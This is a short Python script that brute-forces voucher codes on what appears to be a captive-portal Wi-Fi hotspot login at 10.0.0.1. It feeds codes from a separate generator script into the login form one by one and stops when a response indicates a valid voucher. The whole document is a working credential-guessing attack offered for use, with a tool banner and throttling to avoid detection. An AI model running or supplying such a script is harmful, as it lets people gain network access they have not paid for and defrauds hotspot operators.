import requests
import subprocess
import urllib3
import time
from bs4 import BeautifulSoup
import banner

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

url = "http://10.0.0.1/login"

# Run generator.py and capture its output
result = subprocess.run(["python", "generator.py"], capture_output=True, text=True)
vouchers = result.stdout.strip().split("\n")

session = requests.Session()

banner.print_banner()

for voucher in vouchers:
    data = {
        "username": voucher
    }
    try:
        response = session.post(url, data=data, timeout=5)

        print(f"\n🔹 Voucher tried: {voucher}")

        # Parse HTML
        soup = BeautifulSoup(response.text, "html.parser")

        if "http://10.0.0.1/status" in response.text:
            print(f"✅ Voucher {voucher} is valid!")
            break
        else:
            print(f"❌ Voucher {voucher} is invalid.")

        time.sleep(0.2)  # prevent flooding

    except requests.RequestException as e:
        print(f"⚠️ Error with voucher {voucher}: {e}")
